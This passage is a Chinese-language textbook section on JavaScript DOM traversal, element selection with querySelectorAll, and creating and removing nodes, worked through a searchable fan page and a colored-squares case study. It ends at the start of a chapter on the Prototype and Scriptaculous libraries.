<p>This is a paragraph of text with a <a href="/path/to/another/page.html">link</a>.</p>
```

![](img/b9238616310716971170a44e5b96fc70_377_0.png)

关于这棵树，有几点需要注意：

- 诸如 "This is a paragraph..." 之类的纯文本会被表示为文本节点。我们不把文本视为元素，但它仍然是树的一部分。
- 链接后面的文本（仅由一个句点组成）也有自己的文本节点。
- 链接由一个元素节点组成，内部有一个子文本节点，表示单词 "link"，即链接的内部文本内容。

在本教材中，我们大部分想要处理的节点都是元素节点，但理解其他节点也存在很重要。有时其他节点（特别是文本节点）会出现，我们必须绕过它们或以其他方式与它们交互。

## 9.3.2 遍历属性和方法

每个 DOM 节点对象都有几个属性，用于将其与其他附近的节点连接起来。其中许多列于表 9.12。这些属性中的每一个都是对另一个 DOM 对象的引用。如果不存在这样的对象（例如，如果节点没有子节点或没有下一个兄弟节点），则该属性为 null。





| 属性名称 | 描述 |
| :--- | :--- |
| parentNode | 包含此节点的元素 |
| previousSibling, nextSibling | 具有相同父节点的相邻节点 |
| firstChild, lastChild | 此节点子节点列表的开始/结束 |
| childNodes | 此节点所有子节点的数组 |

表 9.12 DOM 节点属性

这些属性将 DOM 节点链接成可在 JavaScript 代码中遍历的树结构。图 9.5 显示了用于表示图 9.4 的 HTML 代码而创建的一些链接。段落的 firstChild 是表示文本 "This is a paragraph of text with a" 的文本节点。该文本节点的 nextSibling 是表示 a 链接标签的元素节点。a 节点的 firstChild 是表示节点内单词 "link" 的文本节点。

![](img/b9238616310716971170a44e5b96fc70_378_0.png)

图 9.5 HTML 片段的 DOM 树结构

例如，如果你有一个存储在名为 myParagraph 的变量中的段落元素引用，并想将链接的文本从 "link" 更改为 "foosball"，可以编写以下 JavaScript 代码（注释指示每个引用所指向的节点）：

```
// <p> "This..." <a> "link"
myParagraph.firstChild.nextSibling.firstChild.textContent = "foosball";
```

### 9.3.3 遍历元素

诸如 firstChild 和 nextSibling 之类的树链接属性很有用，但它们也有一些严重的缺点。首先，当你试图深入嵌套的标签集合中“钻”进去时，使用它们可能会很乏味。其次，使用它们时容易遇到一些微妙的 bug。例如，考虑以下 HTML 代码。查看 id 为 foo 的 div，它有多少个子节点（换句话说，其 childNodes 数组中有多少个元素）？

```
<div id="foo">
<p>
This is a paragraph of text with a
<a href="page.html">link</a>
</p>
</div>
```

大多数人说是 1，表示段落。其他人看到该段落内的 <a> 标签，并错误地将其计为 div 的子节点，因此猜测是 2。但正确答案是 3 个子节点：

- 表示 "\n\t" 的文本节点（段落之前）
- 表示 <p> 的元素节点
- 表示 "\n" 的文本节点（段落之后）

从技术上讲，div 还有一个表示其 id 属性的属性节点。但该属性节点不会出现在 div 的 DOM 对象的 childNodes 中。

真麻烦。我们通常不想直接与属性节点或文本节点交互；元素要有趣得多。因此，如果我们真的想遍历 DOM 树并以有趣的方式操作其元素，就需要一组更强大的工具。

### 9.3.4 选择元素组

我们已经看到了许多通过 id 访问特定元素的示例。但通常我们关心的是元素组。例如，我们如何在 JavaScript 代码中完成以下每一项？

- 单击“Go”按钮时，将所有 class 为 puzzle 的 div 移动到随机 x/y 位置。
- 当用户将鼠标悬停在迷宫边界上时，将所有迷宫墙壁变为红色。
- 将 id 为 students 的 ul 列表中每隔一项的背景改为灰色。

每个任务都涉及修改一组元素，使其具有共同的新功能或样式。在本节中，我们将看到如何选择这样一组元素并逐一处理。全局 document 对象（以及每个 DOM 元素对象）包含返回匹配特定条件的节点或节点数组的方法。提供的方法如表 9.13 所示。

| 方法名称 | 描述 |
| :--- | :--- |
| getElementById(id) | 返回具有给定 HTML id 属性的 DOM 元素 |
| getElementsByTagName(tag) | 返回具有给定 HTML 元素的 DOM 元素数组，例如 "div" |
| getElementsByName(name) | 返回具有给定 name 属性的 DOM 元素数组（例如，一组中的所有单选按钮） |
| querySelector(sel), querySelectorAll(sel) | 分别返回匹配给定 CSS 样式选择器字符串的第一个元素（或所有元素） |

表 9.13 DOM 节点选择方法

例如，要将页面上每个段落的背景色设置为黄色，可以编写示例 9.34 中所示的代码。

```
// set all paragraphs to have a yellow background color
var allParagraphs = document.getElementsByTagName("p");
for (var i = 0; i < allParagraphs.length; i++) {
    allParagraphs[i].style.backgroundColor = "yellow";
}
```

### 示例 9.34 按名称获取元素

DOM 节点选择方法实际上存在于每个 DOM 元素对象中（而不仅仅是父级 document 对象）。你可以在 DOM 中的任何元素上调用这些方法，以仅选择该元素内包含的子元素。例如，以下 HTML 代码包含 3 个段落，后 2 个段落将由示例 9.35 中的 JavaScript 代码返回。

```
<p>This paragraph won't be affected!</p>
<div id="footer">
<p>1234 Street</p>
<p>Atlanta, GA</p>
</div>
```

```
var footer = document.getElementById("footer");
var footerParagraphs = footer.getElementsByTagName("p");
for (var i = 0; i < footerParagraphs.length; i++) {
    footerParagraphs[i].style.backgroundColor = "yellow";
}
```

### 示例 9.35 在另一个元素中选择元素

## 示例程序：可搜索文本

许多网站都希望有一个搜索功能，允许用户在页面中搜索给定的字符串或关键字。假设我们已经为自己最喜欢的体育团队建立了一个粉丝网站，并希望该网站具有此类功能。该网站的主要文本内容放置在 id 为 main 的 div 内的段落中。

示例 9.36 显示了初始 HTML 代码及其在浏览器中的外观。

我们希望搜索功能能将包含所搜索短语的任何段落高亮显示为黄色。在开始使用 JavaScript 之前，让我们为高亮段落设置一个具有所需外观的 CSS 类。这样，在我们的 JS 代码中，我们可以不显眼地将匹配段落设置为使用 CSS 类，而不是使用 DOM 设置所有样式属性。示例 9.37 显示了 CSS 代码。（我们还需要在 HTML 页面的头部插入一个 link 标签，以将此 CSS 文件附加到页面。）

```
<div id="main">
<p>The Phoenix Suns are a professional basketball team based in
Phoenix, Arizona. They are members of the ...</p>
<p>The Suns have been generally successful since they began play as an
expansion team in 1968. In forty years of play they have posted ...</p>
<p>On January 22, 1968, the NBA awarded expansion franchises to an
ownership group from Phoenix and one from Milwaukee. ...</p>
<ul>
<li>Richard L. Bloch, investment broker/real estate developer....</li>
<li>Karl Eller, outdoor advertising company owner and former....</li>
<li>Donald Pitt, Tucson-based attorney....</li>
<li>Don Diamond, Tucson-based real estate investor.</li>
</ul>
</div>
<p>Page by Marty Stepp. <br />
Some (all) information taken from Wikipedia.</p>
<hr />
<div>
Search for text:
<input id="searchtext" type="text" />
<button id="searchbutton">Search</button>
</div>
```

凤凰城太阳队是一支位于亚利桑那州凤凰城的职业篮球队。他们是国家篮球协会（NBA）西部联盟太平洋赛区的成员。

太阳队自 1968 年作为扩张球队开始比赛以来一直相当成功。在四十年的比赛中，他们已经取得了十七个五十胜赛季。

1968 年 1 月 22 日，NBA 将扩张特许权授予了来自凤凰城和密尔沃基的一个所有权组 ...

- Richard L. Bloch，投资经纪人/房地产开发商，前图森居民；
- Karl Eller，户外广告公司所有者，前亚利桑那州足球运动员；
- Donald Pitt，图森律师；以及
- Don Diamond，图森房地产投资者。

页面由 Marty Stepp 制作
部分（全部）信息摘自维基百科。

搜索文本：搜索

### 示例 9.36 可搜索粉丝网站 HTML 代码

```
/* A style for paragraphs that have been highlighted from a search. */
.highlighted {
background-color: yellow;
border: 1px dashed #666660;
font-weight: bold;
}
```

### 示例 9.37 可搜索粉丝网站高亮显示的 CSS 代码





现在让我们编写 JavaScript 代码。页面加载时，我们将一个函数作为 onclick 处理程序附加到“搜索”按钮：

```
window.onload = function() {
document.getElementById("searchbutton").onclick = searchClick;
};
```

在 searchClick 函数中，我们需要检查页面主部分中的每个段落，看它是否与用户输入的搜索短语匹配。为此，首先我们获取主部分的 DOM 对象，然后请求它按标签名 "p" 返回所有元素：

```
function searchClick() {
var main = document.getElementById("main");
var mainParas = main.getElementsByTagName("p");
for (var i = 0; i < mainParas.length; i++) {
...
}
}
```

要查看段落文本是否与搜索短语匹配，首先必须将搜索短语本身作为 searchtext 元素的值获取。然后，我们可以通过在段落的 innerHTML 上调用 indexOf 方法，将其与每个段落进行匹配测试。请记住，innerHTML 是一个字符串，而 indexOf 方法返回一个字符串在另一个字符串中的索引位置（如果未找到则返回 -1）。因此，索引 >= 0 表示搜索短语包含在段落中。如果段落包含搜索短语，我们将使用段落的 className 属性将其 class 属性设置为 "highlighted"。示例 9.38 显示了页面的完整 JavaScript 代码。图 9.6 显示了在浏览器中搜索给定字符串后的结果外观。

```
window.onload = function() {
document.getElementById("searchbutton").onclick = searchClick;
};

// Called when the Search button is clicked.
// Looks for paragraphs matching a search string and highlights them.
function searchClick() {
var searchPhrase = document.getElementById("searchtext").value;

var main = document.getElementById("main");
var mainParas = main.getElementsByTagName("p");

for (var i = 0; i < mainParas.length; i++) {
if (mainParas[i].innerHTML.indexOf(searchPhrase) >= 0) {
mainParas[i].className = "highlighted"; // highlight
} else {
mainParas[i].className = null; // un-highlight
}
}
}
```

### 示例 9.38 可搜索粉丝网站完整 JavaScript 代码

菲尼克斯太阳队是一支位于亚利桑那州菲尼克斯的职业篮球队。他们是国家篮球协会（NBA）西部联盟太平洋赛区的成员。...

太阳队自1968年作为扩张球队开始参赛以来，成绩一直相当出色。在四十年的比赛中，他们取得了十七个五十胜赛季...

1968年1月22日，NBA将扩张特许权授予了来自菲尼克斯和密尔沃基的两个所有权集团...

- Richard L. Bloch，投资经纪人/房地产开发商，前图森居民；
- Karl Eller，户外广告公司老板，前亚利桑那州橄榄球运动员；
- Donald Pitt，图森律师；
- Don Diamond，图森房地产投资者。

页面由 Mary Stepp 制作。

部分（全部）信息摘自维基百科

![](img/b9238616310716971170a44e5b96fc70_383_0.png)

### 图 9.6 浏览器中可搜索粉丝网站的外观

按给定标签名处理所有节点的能力并不十分灵活。通常，我们希望以其他方式处理一组相关节点，例如具有某个 CSS 类的所有元素，或页面特定 div 内 ol 中的所有 li 项。

为了应对这类情况，HTML5 中的 DOM 添加了一些用于访问节点组的强大方法。querySelectorAll 方法已添加到 document 对象以及其他每个 DOM 对象中，它接受一个表示 CSS 选择器的字符串参数，并返回与该选择器匹配的所有元素的 DOM 对象数组。你传入的选择器是一个字符串，遵循与 CSS 选择器相同的语法。

请记住，选择器是 CSS 规则中位于 { 花括号之前的部分，用于描述样式应用于哪些标签。选择器可以很简单，例如“p”用于选择所有段落，也可以很复杂，例如“div#topmenu > img.banner”用于选择直接位于 id 为 topmenu 的 div 元素内部的所有具有 banner 类的 img 元素。

| 方法名称 | 描述 |
| :--- | :--- |
| querySelector(sel) | 返回与给定 CSS 选择器字符串匹配的第一个元素 |
| querySelectorAll(sel) | 返回与给定 CSS 选择器字符串匹配的所有元素数组，例如“div#sidebar > li” |

### 表 9.14 document 对象中的基于选择器的方法

例如，如果你想隐藏位于 id 为 news 的 div 内部的所有具有 announcement 类的段落，可以这样写：

```
var paragraphs = document.querySelectorAll("div#news p.announcement");
for (var i = 0; i < paragraphs.length; i++) {
    paragraphs[i].style.visibility = "hidden";
}
```

即使你的 CSS 文件没有为该组定义样式规则，也可以使用 document.querySelectorAll 选择一组元素。例如，即使你的 CSS 文件没有针对 p 标签的任何规则，选择所有段落也是可以的；或者，即使某个类没有附加任何特定样式，选择具有给定 class 属性的所有元素也是可以的。

document.querySelectorAll 有效地取代了其他多元素选择技术，使用起来也更简单、更愉悦。因此，它是我们推荐的访问节点组的方式，也是我们在其余示例中将使用的方式。

许多学生在首次使用 querySelectorAll 函数时会犯简单的错误。例如，很容易忘记在要选择的类前写句点（.），或在要选择的 id 前写井号（#）。示例 9.39 展示了使用该函数获取所有具有 control 类的元素的两次尝试。但第一次调用将返回一个空数组，因为没有名为 control 的标签元素。第二行显示了正确的调用。

### 常见错误
缺少 querySelectorAll

```
var gameButtons = document.querySelectorAll("control"); // incorrect
var gameButtons = document.querySelectorAll(".control"); // correct
```

### 示例 9.39 常见错误：使用 querySelectorAll 时忘记 . 或 #

另一个需要记住的重要事项是，document.querySelectorAll 返回一个元素数组（即使只有一个元素与给定查询匹配），而 document.getElementById 始终返回单个结果。如果你想对这些 DOM 对象执行某些操作，必须遍历结果并逐个处理。示例 9.40 中的第一行错误地尝试将具有 pacman 类的按钮设置为红色文本。随后的代码正确地遍历每个元素并将样式应用到它上面。

```
document.querySelectorAll(".pacman").style.color = "red"; // incorrect
```

```
var gameButtons = document.querySelectorAll(".pacman");
for (var i = 0; i < gameButtons.length; i++) {
  gameButtons[i].style.color = "red"; // correct
}
```

### 示例 9.40 常见错误：将 querySelectorAll 结果视为单个元素

即使你传入的选择器只匹配一个元素，结果仍然作为数组返回（仅包含一个元素的数组）。你必须遍历返回的元素（如果有很多元素），或者访问特定索引处的元素。如果你确定数组只包含一个元素，可以改为调用 document.querySelector，它仅返回与给定选择器匹配的第一个元素（如果不存在这样的元素，则返回 null），如示例 9.41 所示。

```
document.querySelector(".pacman").style.color = "red"; // set one element
```

### 示例 9.41 使用 document.querySelector 修改单个元素

在后面的章节中，我们将学习一些 JavaScript 库，它们可以使以复杂方式选择和操作节点组变得更加容易。

## 9.3.5 创建和删除节点

有时，在 JavaScript 代码中从页面添加和删除整个元素很有用。document 对象具有一个名为 createElement 的方法，它创建并返回表示给定类型元素的新空 DOM 节点。这个新节点对象的属性可以像任何其他 DOM 对象一样设置。示例 9.42 显示了创建新 h2 元素的代码。





// create a new <h2> node
var newHeading = document.createElement("h2");
newHeading.style.color = "green";
newHeading.innerHTML = "This is a heading";
```

### 示例 9.42 创建新的 DOM 节点对象

仅创建一个节点并不会让它在页面上显示。你必须通过将新创建的节点添加到页面上某个现有元素的子列表中，来显式地将其添加到页面。DOM 元素对象具有用于更改其子列表的以下方法，如表 9.15 所示。

| 方法名 | 描述 |
|---|---|
| appendChild(node) | 将给定节点放在该节点子列表的末尾 |
| insertBefore(new, old) | 将给定新节点放在该节点子列表中 old 之前 |
| removeChild(node) | 从该节点子列表中移除给定节点 |
| replaceChild(new, old) | 用新节点替换给定子节点 |

### 表 9.15 用于添加节点的 DOM 节点方法

示例 9.43 中的代码在每次点击按钮时向现有 div 添加一个段落。

```
<div id="paragrapharea">
<button id="add">Add a paragraph</button>
</div>
```

```
window.onload = function() {
var button = document.getElementById("add");
button.onclick = addParagraphClick;
};
```

```
function addParagraphClick() {
var paragraph = document.createElement("p");
paragraph.innerHTML = "All work and no play makes Jack a dull boy";
var area = document.getElementById("paragrapharea");
area.appendChild(paragraph);
}
```

![](img/b9238616310716971170a44e5b96fc70_385_0.png)

### 示例 9.43 向页面添加节点

## 自我检查

- 13. 各种 DOM 对象之间是如何连接的？

- 14. DOM 节点的三种类型是什么？哪些类型出现在其他节点的子节点和兄弟节点列表中？

- 15. 考虑以下代码片段。footer 节点有多少个子节点，它们是什么？它有多少个兄弟节点，它们是什么？

```
<p>This paragraph won't be affected!</p>
<div id="footer">
<p>1234 Street</p>
<p>Atlanta, GA</p>
</div>
```

- 16. 使用 DOM 遍历页面时，如何避免文本节点并仅关注元素节点？提供了哪些方法来帮助实现此目标？

- 17. 如何获取页面中 id 为 container 的 div 内、具有 CSS 类 story 的所有段落（p）元素的 DOM 对象？

- 18. 假设页面有一个 id 为 main 的 div。编写 JavaScript 代码，将该 div 中的每个列表项（li）更改为使用斜体字体。

- 19. 假设页面有一个 id 为 main 的 div。编写 JavaScript 代码，在该 div 顶部插入一个新的 h1 标题，文本为 "Welcome to my page!"。

- 20. 假设页面有一个 id 为 main 的 div。编写 JavaScript 代码，从该 div 中删除每隔一个段落。例如，如果该 div 包含六个段落，则应删除第二个、第四个和第六个段落。

## 9.4 案例研究：彩色方块

假设我们要编写一个页面，显示一堆随机颜色和位置的方块。由于它们是随机定位的，有些方块会部分出现在其他方块之上。当用户点击一个方块时，该方块会移到最上方，以便其他方块不会遮挡它。如果用户双击一个方块（或点击一个已经在最上方的方块），该方块将从页面中删除。页面还将有按钮，允许用户添加一个方块或为所有方块选择新的随机颜色。图 9.7 显示了其期望的外观。

![](img/b9238616310716971170a44e5b96fc70_387_0.png)

### 图 9.7 彩色方块的期望外观

我们将把对这个问题的探索分解为以下步骤：

- 1. 为页面创建初始 HTML 和 CSS 代码。
- 2. 使用 JavaScript 代码创建具有随机位置和颜色的方块。
- 3. 实现按钮以添加方块或更改现有方块的颜色。
- 4. 处理点击方块以将其移到前面或删除它们。

### 9.4.1 初始 HTML/CSS 代码

让我们从示例 9.44 所示的 HTML body 代码开始。这个文件没什么内容，因为我们将在 JavaScript 中完成大部分繁重工作。事实上，页面一开始甚至没有任何方块。我们将使用 DOM 创建它们并将其添加到页面。

```
<div id="squarearea"></div>
<div>
<button id="add">Add Square</button>
<button id="colors">Change Colors</button>
</div>
<p>Click a square to move it to the front.</p>
```

### 示例 9.44 方块 HTML 代码

假设每个方块都是一个绝对定位的 50x50px 方形 div，带有 2px 黑色边框。由于我们将在稍后的 JavaScript 代码中创建方块，可以在 DOM 中设置所有这些样式。但由于这些是所有方块共享的通用样式，使用 CSS 设置它们更加整洁。示例 9.45 显示了通用 CSS 代码。该代码还定义了方块区域的整体样式。它是一个 700x300px 的盒子，带有自己的黑色边框。回顾布局章节，我们必须将其 position 设置为 relative，以便内部绝对定位的元素相对于方块区域定位，而不是相对于页面的顶部/左侧。

```
/* Style sheet for colored squares example */
.square {
 width: 50px;
 height: 50px;
 border: 2px solid black;
 position: absolute;
}

#squarearea {
 width: 700px;
 height: 300px;
 border: 2px solid black;
 position: relative;
}
```

![](img/b9238616310716971170a44e5b96fc70_388_0.png)

点击方块将其移到前面。再次点击将其删除。

### 示例 9.45 方块 CSS 代码

### 9.4.2 创建方块

当页面加载时，我们希望创建随机数量的方块；假设所需范围是 30 到 50 个方块（包含）。要生成该范围内的随机数，可以调用 Math.random 函数并将其乘以随机范围的大小（50 - 30 + 1 = 21），然后加上范围的最小值（30）。

```
var squareCount = parseInt(Math.random() * 21) + 30;
```

我们希望一个循环来创建 squareCount 个随机定位和着色的形状。我们希望创建许多 div 并给它们随机位置。这些 div 中的每一个都将使用我们刚刚定义的 CSS 类 square。我们将在这里使用 document.createElement 来创建每个 div。以下代码可让我们入门：

```
var square = document.createElement("div");
square.className = "square";
```

方块必须随机定位和着色。暂时忽略颜色，先全部设为白色，专注于位置。要定位方块，必须将其 left 和 top 样式属性设置为 700x300px squarearea 范围内的随机值。由于方块大小为 50px，这意味着我们在 0 到 650 之间选择随机的 left x 值，在 0 到 250 之间选择随机的 y 值。回顾一下，left 和 top 等属性是字符串，值后面必须带有单位。我们不将 left 设置为 346，而是将其设置为 "346px" 这样的字符串。例如：

```
square.style.left = parseInt(Math.random() * 650) + "px";
```

一旦设置好新方块的各种属性，我们就通过调用其 DOM 对象的 appendChild 方法将其添加到 squarearea。示例 9.46 显示了完整代码。加载页面后，我们现在可以看到几个随机定位的透明矩形，如预期所示。

```
window.onload = function() {
    var squareArea = document.getElementById("squarearea");
    var squareCount = parseInt(Math.random() * 21) + 30;
    for (var i = 0; i < squareCount; i++) {
        var square = document.createElement("div"); // create a square
        square.className = "square";
        square.style.left = parseInt(Math.random() * 650) + "px";
        square.style.top = parseInt(Math.random() * 250) + "px";
        squareArea.appendChild(square);
    }
});
```

![](img/b9238616310716971170a44e5b96fc70_389_0.png)

点击方块将其移到前面。再次点击将其删除。

### 示例 9.46 随机定位的方块

接下来，让我们给每个方块赋予随机颜色。生成随机颜色是一项有用的通用能力，因此让我们创建一个 getRandomColor 函数，它返回一个随机颜色字符串，例如 "#f08a7c"。我们只需要在 0-9 或 a-f 范围内选择 6 个字符。实现此目的的一个巧妙技巧是



是将所有合法字符选项放入字符串或数组中，然后从该字符串/数组中随机选择 6 个字符。示例 9.47 展示了该函数的完整代码。

```javascript
// Generates and returns a random color string such as "#f08a7c".
function getRandomColor() {
  var letters = "0123456789abcdef";
  var result = "#";
  for (var i = 0; i < 6; i++) {
    result += letters.charAt(parseInt(Math.random() * letters.length));
  }
  return result;
}
```

### 示例 9.47 生成随机颜色的代码

有了这个函数后，我们可以在 window.onload 处理程序中调用它，将每个方块的随机颜色设置为其 backgroundColor 样式属性。示例 9.48 展示了新代码。点击方块时它们仍然没有任何反应，两个按钮也是如此。

```
square.style.backgroundColor = getRandomColor();
...
```

![](img/b9238616310716971170a44e5b96fc70_390_0.png)

点击一个方块将其移到最前面。再次点击将其删除。

### 示例 9.48 随机颜色的方块

## 9.4.3 添加方块，更改颜色

现在让我们来处理这两个按钮。点击“添加方块”按钮应该向页面添加一个方块。我们已经编写了向页面添加方块的代码，但它目前直接写在 window.onload 处理程序中，因此可重用性不高。让我们将此代码放入自己的函数中，以便在页面加载时以及点击“添加方块”按钮时都可以调用它。示例 9.49 展示了从 window.onload 中剪切出来的此函数的代码。

```javascript
// Creates and adds a new square div to the page.
function addSquare() {
    var square = document.createElement("div");
    square.className = "square";
    square.style.left = parseInt(Math.random() * 650) + "px";
    square.style.top = parseInt(Math.random() * 250) + "px";
    square.style.backgroundColor = getRandomColor();

    var squareArea = document.getElementById("squarearea");
    squareArea.appendChild(square);
}
```

### 示例 9.49 添加方块的函数

window.onload 处理程序当然应该调用此函数，而不是重复相同的代码。我们还需要在 window.onload 代码中为两个按钮附加点击处理程序。示例 9.50 展示了对代码的修改；changeColors 函数尚未编写。

```javascript
window.onload = function() {
    var add = document.getElementById("add");
    add.onclick = addSquare;
    var colors = document.getElementById("colors");
    colors.onclick = changeColors;

    // create several randomly positioned squares
    var squareCount = parseInt(Math.random() * 21) + 30;
    for (var i = 0; i < squareCount; i++) {
        addSquare();
    }
}
```

### 示例 9.50 重构后的 window.onload 处理程序

既然“添加方块”按钮的代码已经编写完毕，现在是时候处理“更改颜色”按钮了。点击该按钮时，它应该为页面上的每个方块赋予一个新的随机颜色。我们已经使用 getRandomColor 函数编写了为方块分配随机颜色的逻辑，因此我们需要获取页面上每个方块的 DOM 对象，并将该逻辑重新应用到每个方块上。

我们可以通过使用适当的 CSS 选择器字符串调用 document.querySelectorAll 方法，来获取页面 squarearea 部分中所有 div 的 DOM 对象。然后遍历这些 div，为每个 div 应用新的背景颜色。示例 9.51 展示了此函数的代码。

```javascript
// Gives a new randomly chosen color to every square on the page.
function changeColors() {
    var squares = document.querySelectorAll("#squarearea div");
    for (var i = 0; i < squares.length; i++) {
        squares[i].style.backgroundColor = getRandomColor();
    }
}
```

### 示例 9.51 重新为每个方块着色的函数

图 9.8 展示了页面的初始外观、点击“添加方块”按钮多次后的外观，以及点击“更改颜色”按钮后的外观。

![](img/b9238616310716971170a44e5b96fc70_392_0.png)

图 9.8 点击两个按钮

## 9.4.4 可点击的方块

最后，让我们使方块可点击，以便将它们移到最前面。要使方块可点击，我们必须在 addSquare 函数中创建每个方块时为其附加一个 onclick 处理程序，如示例 9.52 所示。实际的处理程序函数 squareClick 尚未编写。

```javascript
function addSquare() {
    var square = document.createElement("div");
    ...
    square.onclick = squareClick;
    ...
    var squareArea = document.getElementById("squarearea");
    squareArea.appendChild(square);
}
```

### 示例 9.52 为方块附加点击处理程序

要将方块移到最前面，点击处理程序应该为被点击方块的 z-index 属性设置一个较大的值。让我们初始化一个全局变量来存储当前的最大 z-index，选择一个足够大的数字，例如 1000，它将高于任何方块的默认 z-index。每次点击方块时，我们都会将其设置为使用我们的大 z-index 值，并将值增加 1，以便下次点击会导致更大的值。示例 9.53 展示了新代码。

```javascript
var maxZ = 1000; // z-index of rectangle that gets clicked
...
```

```javascript
// Called when a square is clicked; moves it to the top.
function squareClick() {
    maxZ++;
    this.style.zIndex = maxZ;
}
```

### 示例 9.53 可点击方块的代码

我们还必须确保，如果用户点击已经位于最顶层的方块，该方块将从页面中删除。我们可以通过检查方块的 zIndex 属性是否等于迄今设置的最大 z 值，来检测方块是否已经位于所有其他方块的顶部。要从页面中删除一个方块，我们需要联系其父节点，并告诉它将该方块作为子节点移除。由于方块在 onclick 处理程序中将自身称为 this，因此移除它的代码如下：

```javascript
this.parentNode.removeChild(this); // remove square
```

示例 9.54 展示了完整的修改后的 squareClick 处理程序代码，以及方块被点击一次然后再点击第二次时的页面外观。

```javascript
// Called when a square is clicked; moves it to the top or removes it.
function squareClick() {
    var oldZ = parseInt(this.style.zIndex);
    if (oldZ == maxZ) {
        this.parentNode.removeChild(this); // square is on top; remove it
    } else {
        maxZ++;
        this.style.zIndex = maxZ;
    }
}
```

![](img/b9238616310716971170a44e5b96fc70_393_0.png)

### 示例 9.54 可点击方块的代码

在完成代码编写时，我们将应用本章前面描述的模块模式，以避免引入任何全局符号。作为另一种良好的编码实践，我们将在代码顶部插入 "use strict" 声明，以在支持的浏览器中启用严格语法检查，如前一章所述。严格声明可以放在我们的匿名包装函数内部，以便严格性仅适用于我们的代码。

## 9.4.5 最终文件内容

在前面各部分所做的所有更改之后，coloredSquares.js 的完整代码如示例 9.55 所示。HTML/CSS 与其初始版本未发生变化，因此未显示。

```javascript
(function() {
	"use strict";
	var maxZ = 1000; // z-index of rectangle that gets clicked
	window.onload = function() {
		var add = document.getElementById("add");
		add.onclick = addSquare;
		var colors = document.getElementById("colors");
		colors.onclick = changeColors;
		var squareCount = parseInt(Math.random() * 21) + 30;
		for (var i = 0; i < squareCount; i++) { // create random squares
			addSquare();
		}
	};
	// Gives a new randomly chosen color to every square on the page.
	function changeColors() {
		var squares = document.querySelectorAll("#squarearea div");
		for (var i = 0; i < squares.length; i++) {
			squares[i].style.backgroundColor = getRandomColor();
		}
	}
	// Creates and adds a new square div to the page.
	function addSquare() {
		var square = document.createElement("div");
		square.className = "square";
		square.style.left = parseInt(Math.random() * 650) + "px";
		square.style.top = parseInt(Math.random() * 250) + "px";
		square.style.backgroundColor = getRandomColor();
		square.onclick = squareClick;
		var squareArea = document.getElementById("squarearea");
		squareArea.appendChild(square);
	}
	// Generates and returns a random color string such as "#f08a7c".
	function getRandomColor() {
		var letters = "0123456789abcdef";
		var result = "#";
		for (var i = 0; i < 6; i++) {
			result += letters.charAt(parseInt(Math.random() * letters.length));
		}
		return result;
	}
	// Called when a square is clicked; moves it to the top or removes it.
	function squareClick() {
		var oldZ = parseInt(this.style.zIndex);
		if (oldZ == maxZ) {
			this.parentNode.removeChild(this); // square is on top; remove it
		} else {
			maxZ++;
			this.style.zIndex = maxZ;
		}
	}
})();
```





## 章节摘要

- 非侵入式 JavaScript 是一种在不将任何 JavaScript 代码放入 HTML 页面 body 的情况下附加事件处理程序的方法，这能让你拥有更简洁的 HTML 代码，并清晰地分离内容、表现和行为。
- Web 浏览器提供六个重要的全局对象，你可以在 JavaScript 代码中访问它们：document、window、location、navigator、screen 和 history。
- 非侵入式 JavaScript 通过在 JavaScript 代码中将事件处理程序附加到 window.onload 事件的处理程序内来实现。
- 文档对象模型（DOM）包含表示页面上元素、属性和文本的节点对象。DOM 对象具有模仿 HTML 中相应属性的属性，例如 src 和 id。
- 你可以通过设置 DOM 对象的 style 对象的属性来设置其样式。
- DOM 节点以树状结构相互连接。你可以使用 firstChild 和 nextSibling 等节点属性遍历 DOM 树的结构。
- 你可以使用 document.getElementsByTagName 和 document.querySelectorAll 等方法来选择和操作 DOM 元素节点组。
- 节点可以动态创建，并添加到页面中或从页面中移除。节点是使用 document.createElement 方法创建的。

## 参考文献

- 非侵入式 JavaScript 的七条规则：
  - http://icant.co.uk/articles/seven-rules-of-unobtrusive-javascript/
- Mozilla DOM 参考，window: https://developer.mozilla.org/en/DOM/window:
- W3Schools DOM 教程: http://www.w3schools.com/htmldom/
- W3Schools，DOM 节点参考: http://www.w3schools.com/dom/dom_node.asp
- Quirksmode DOM 教程: http://www.quirksmode.org/dom/intro.html
- Quirksmode 关于 this 关键字: http://www.quirksmode.org/js/this.html
- Ryan 的 DOM 教程：
  - http://www.pagesource.com/dhtml/ryan/part4-1.html
- GUIStuff，DOM 修改：
  - http://www.guistuff.com/javascript/js_dom_a2.html

# 第 10 章 Prototype 和 Scriptaculous 库

![](img/b9238616310716971170a44e5b96fc70_396_0.png)

## 简介

本章将探讨两个有用的库，它们使 JavaScript 编程更加容易，并引入强大的新功能。

首先我们讨论 Prototype（可在 http://prototypejs.org/ 获取），这是一个强大的库，包含许多对 JavaScript 的有用扩展，使语言更易于使用。Prototype 为 JavaScript 语言添加了大量功能，同时改进了 DOM 和事件驱动编程。它将帮助我们编写与多种 Web 浏览器兼容的强大应用程序。

其次，我们讨论一个名为 Scriptaculous（http://script.aculo.us/）的库，它扩展了 Prototype，帮助你在页面上制作复杂的视觉效果和动画。

| 章节大纲 |
| :--- |
| 10.1 Prototype |
| 10.1.1 Prototype 简介 |
| 10.1.2 语言改进 |
| 10.1.3 Prototype 与 DOM |
| 10.1.4 访问样式 |
| 10.1.5 遍历 DOM |
| 10.2 Scriptaculous |
| 10.2.1 视觉效果 |
| 10.2.2 拖放 |
| 10.2.3 控件和声音 |

## 10.1 Prototype

JavaScript 是一种强大的语言，但该语言和 DOM 都有许多缺陷，使用起来可能很笨拙。有一些对象和方法非常有用，但不存在于 ECMA 标准中。此外，相同的代码在每个浏览器中的行为不总是相同的。在 Firefox、Safari 等浏览器中运行良好的代码在 IE 中可能会失败，反之亦然。许多 Web 开发人员通过使用 hack 来绕过这些问题，即明确测试正在使用的浏览器，并在每种情况下使用不同的代码。

许多组织尝试通过创建标准功能库来添加到你的 JavaScript 程序中，以绕过这些问题。一些最流行的库包括 jQuery、Dojo、MooTools、Scriptaculous 和 Prototype。所有这些库都扩展了 JavaScript，以便更轻松地遍历 DOM、响应事件并处理浏览器兼容性。

从某种意义上说，jQuery 已经赢得了 JavaScript 库之战；它是当今世界上使用最广泛的 JavaScript 库。但作者认为其语法和风格与典型的 JavaScript 编码模式相差太大。我们更喜欢 Prototype，这是一个更微妙、更温和的库，旨在增强 JavaScript 而不是重新发明它。Prototype 的语法和整体感觉更接近传统 JavaScript。Prototype 在 Web 开发社区中也拥有坚实的盟友，并且它是 Scriptaculous 的基础，Scriptaculous 是另一个免费的 JavaScript 库，允许 Web 程序员为他们的网页添加炫酷的视觉效果。

#### 10.1.1 Prototype 简介

